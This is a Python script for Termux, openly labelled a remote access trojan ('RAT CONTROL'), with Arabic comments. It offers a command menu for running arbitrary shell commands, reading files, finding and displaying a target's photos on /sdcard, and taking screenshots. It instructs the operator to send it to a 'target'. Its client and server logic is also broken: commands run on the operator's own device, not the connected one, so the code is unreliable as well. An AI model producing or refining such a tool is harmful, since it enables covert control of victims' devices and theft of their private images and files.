#!/data/data/com.termux/files/usr/bin/python
import socket
import subprocess
import os
import time
import threading
import sys

def clear():
    os.system('clear')

def banner():
    clear()
    print("""
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║     ██████╗  █████╗ ████████╗    ████████╗ ██████╗  ██████╗ ██╗
║     ██╔══██╗██╔══██╗╚══██╔══╝    ╚══██╔══╝██╔═══██╗██╔════╝ ██║
║     ██████╔╝███████║   ██║          ██║   ██║   ██║██║  ███╗██║
║     ██╔══██╗██╔══██║   ██║          ██║   ██║   ██║██║   ██║██║
║     ██║  ██║██║  ██║   ██║          ██║   ╚██████╔╝╚██████╔╝███████╗
║     ╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝          ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝
║                                                               ║
║              ALL-IN-ONE RAT CONTROL v1.0                      ║
╚═══════════════════════════════════════════════════════════════╝
    """)

def show_commands():
    print("""
╔═══════════════════════════════════════════════════════════════╗
║  COMMANDS:                                                   ║
╠═══════════════════════════════════════════════════════════════╣
║  FILE OPERATIONS:                                            ║
║    ls [path]    - List files                                 ║
║    pwd          - Current directory                          ║
║    cat <file>   - View file                                  ║
║    download <file> - Download file                           ║
╠═══════════════════════════════════════════════════════════════╣
║  IMAGE OPERATIONS:                                           ║
║    images       - Find all images                            ║
║    openimg <path> - Open image                               ║
║    gallery      - Create HTML gallery                        ║
╠═══════════════════════════════════════════════════════════════╣
║  SYSTEM INFO:                                                ║
║    info         - Device information                         ║
║    battery      - Battery status                             ║
║    storage      - Storage info                               ║
║    screenshot   - Take screenshot                            ║
╠═══════════════════════════════════════════════════════════════╣
║  CONTROL:                                                    ║
║    shell <cmd>  - Execute any command                        ║
║    help         - Show this menu                             ║
║    exit         - Close connection                           ║
╚═══════════════════════════════════════════════════════════════╝
    """)

def execute_command(cmd):
    """تنفيذ الأوامر على الجهاز المستهدف"""
    try:
        if cmd.startswith('ls '):
            path = cmd[3:] if len(cmd) > 3 else '.'
            result = subprocess.run(f"ls -la {path}", shell=True, capture_output=True, text=True)
            return result.stdout if result.stdout else result.stderr
        
        elif cmd == 'pwd':
            return os.getcwd()
        
        elif cmd.startswith('cat '):
            path = cmd[4:]
            if os.path.exists(path):
                result = subprocess.run(f"cat {path}", shell=True, capture_output=True, text=True)
                return result.stdout[:2000] if result.stdout else result.stderr
            return "[-] File not found"
        
        elif cmd == 'images':
            result = subprocess.run('find /sdcard -name "*.jpg" -o -name "*.png" -o -name "*.jpeg" 2>/dev/null | head -20', shell=True, capture_output=True, text=True)
            return result.stdout if result.stdout else "[-] No images found"
        
        elif cmd.startswith('openimg '):
            path = cmd[8:]
            if os.path.exists(path):
                os.system(f"termux-open {path}")
                return f"[+] Opening: {path}"
            return f"[-] Image not found: {path}"
        
        elif cmd == 'gallery':
            result = subprocess.run('find /sdcard -name "*.jpg" 2>/dev/null | head -10', shell=True, capture_output=True, text=True)
            images = result.stdout.strip().split('\n')
            html = '<html><head><title>Gallery</title></head><body><h1>Image Gallery</h1>'
            for img in images:
                if img:
                    html += f'<img src="file://{img}" width="200" style="margin:10px">'
            html += '</body></html>'
            with open("/sdcard/gallery.html", "w") as f:
                f.write(html)
            os.system("termux-open /sdcard/gallery.html")
            return "[+] Gallery opened in browser"
        
        elif cmd == 'info':
            import platform
            info = f"""
Device: {platform.node()}
System: {platform.system()} {platform.release()}
Machine: {platform.machine()}
User: {os.getenv('USER', 'unknown')}
"""
            return info
        
        elif cmd == 'battery':
            result = subprocess.run("termux-battery-status 2>/dev/null", shell=True, capture_output=True, text=True)
            return result.stdout if result.stdout else "[-] Install termux-api: pkg install termux-api"
        
        elif cmd == 'storage':
            result = subprocess.run("df -h /sdcard", shell=True, capture_output=True, text=True)
            return result.stdout if result.stdout else "[-] Storage info not available"
        
        elif cmd == 'screenshot':
            os.system("termux-screenshot")
            return "[+] Screenshot saved to /sdcard/Pictures/"
        
        elif cmd.startswith('shell '):
            shell_cmd = cmd[6:]
            result = subprocess.run(shell_cmd, shell=True, capture_output=True, text=True, timeout=30)
            return result.stdout if result.stdout else result.stderr
        
        else:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            return result.stdout if result.stdout else result.stderr
            
    except subprocess.TimeoutExpired:
        return "[-] Command timeout (30 seconds)"
    except Exception as e:
        return f"[-] Error: {e}"

def start_server(port=8888):
    """تشغيل الخادم لاستقبال الاتصالات"""
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', port))
    server.listen(5)
    print(f"[+] Server listening on port {port}")
    print("[+] Waiting for connection...\n")
    
    client, addr = server.accept()
    print(f"[+] Client connected from {addr[0]}\n")
    return client

def start_client(target_ip, port=8888):
    """تشغيل العميل والاتصال بالخادم"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((target_ip, port))
    print(f"[+] Connected to {target_ip}:{port}\n")
    return sock

def control_session(sock, is_server=True):
    """جلسة التحكم الرئيسية"""
    show_commands()
    
    # موضوع لاستقبال الأوامر
    def receive_commands():
        while True:
            try:
                data = sock.recv(8192).decode()
                if not data:
                    break
                print(f"\n[Response]\n{data}\n")
            except:
                break
    
    # بدء موضوع الاستقبال
    if not is_server:
        threading.Thread(target=receive_commands, daemon=True).start()
    
    # إرسال الأوامر
    while True:
        try:
            cmd = input("\033[92m[cmd]>\033[0m ").strip()
            if not cmd:
                continue
            
            if cmd == 'exit':
                sock.send(b'exit')
                print("[+] Closing connection")
                break
            
            if cmd == 'help':
                show_commands()
                continue
            
            if is_server:
                # نحن خادم -> ننفذ الأوامر محلياً
                result = execute_command(cmd)
                print(f"\n{'-'*50}\n{result}\n{'-'*50}")
            else:
                # نحن عميل -> نرسل الأمر للخادم
                sock.send(cmd.encode())
                
        except KeyboardInterrupt:
            print("\n[!] Interrupted")
            break
        except Exception as e:
            print(f"[-] Error: {e}")
            break
    
    sock.close()

def main():
    banner()
    
    print("╔═══════════════════════════════════════════════════════════════╗")
    print("║  OPTIONS:                                                     ║")
    print("║  1. Server mode (Wait for connection - Control target)        ║")
    print("║  2. Client mode (Connect to server - Be controlled)           ║")
    print("╚═══════════════════════════════════════════════════════════════╝")
    
    choice = input("\n[?] Choose (1/2): ").strip()
    
    if choice == '1':
        # وضع الخادم - نتحكم بالجهاز المتصل
        port = input("[?] Port (default 8888): ").strip()
        port = int(port) if port else 8888
        
        print("\n[*] Starting server mode...")
        print("[*] Send this APK to your target or ask them to connect to you")
        print(f"[*] Target should use: python rat_tool.py and choose option 2 with IP: {get_local_ip()}\n")
        
        client = start_server(port)
        control_session(client, is_server=True)
        
    elif choice == '2':
        # وضع العميل - نسمح بالتحكم بجهازنا
        target_ip = input("[?] Target IP (server IP): ").strip()
        if not target_ip:
            print("[-] IP required")
            return
        
        port = input("[?] Port (default 8888): ").strip()
        port = int(port) if port else 8888
        
        print(f"\n[*] Connecting to {target_ip}:{port}...")
        try:
            sock = start_client(target_ip, port)
            control_session(sock, is_server=False)
        except Exception as e:
            print(f"[-] Connection failed: {e}")
    
    else:
        print("[-] Invalid choice")

def get_local_ip():
    """الحصول على IP المحلي"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Goodbye!")
